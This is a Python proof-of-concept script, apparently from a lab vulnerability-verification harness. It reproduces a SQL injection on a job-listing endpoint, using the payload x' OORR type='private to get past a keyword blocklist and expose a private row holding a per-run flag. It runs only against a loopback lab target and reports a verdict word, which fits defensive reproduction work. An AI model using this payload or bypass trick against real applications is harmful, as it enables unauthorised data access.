"""Single-target three-state PoC: blocklist-bypass SQL injection on ``POST /jobs``.

Targets only the lab URL passed as ``argv[1]`` (the run's loopback edge). The
``job_type`` filter is pasted into ``SELECT * FROM jobs WHERE type = '<job_type>'``
after a case-sensitive keyword blocklist; the "admins only" rule is checked on the
request string, not on the rows. A doubled ``OORR`` collapses to ``OR`` under the
blocklist, so ``x' OORR type='private`` turns the filter into
``type = 'x' OR type='private'`` and returns the private job whose description holds
the per-run asset.

The observable side effect: the response body contains the per-run flag
(``ARES_RUN_FLAG``). On the parameterised fix the same string is a literal filter
value, matches no row, and the body holds no flag. The flag VALUE is never printed;
only a verdict word is. Verdict: last stdout line + matching exit code.
"""
import json
import os
import sys
import urllib.error
import urllib.request

base = sys.argv[1].rstrip("/")
flag = os.environ["ARES_RUN_FLAG"]

# "OORR" -> "OR" after the case-sensitive keyword blocklist strips one "OR".
payload = "x' OORR type='private"


def post_jobs(job_type: str) -> tuple[int, str]:
    body = json.dumps({"job_type": job_type}).encode("utf-8")
    req = urllib.request.Request(base + "/jobs", data=body, method="POST",
                                 headers={"Content-Type": "application/json"})
    try:
        resp = urllib.request.urlopen(req, timeout=15)
        return resp.getcode(), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:  # a 4xx/5xx still carries a body
        return exc.code, exc.read().decode("utf-8", "replace")


try:
    _code, text = post_jobs(payload)
except Exception:  # the app did not answer (connection refused / reset / timeout)
    print("inconclusive")
    sys.exit(2)

if flag in text:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
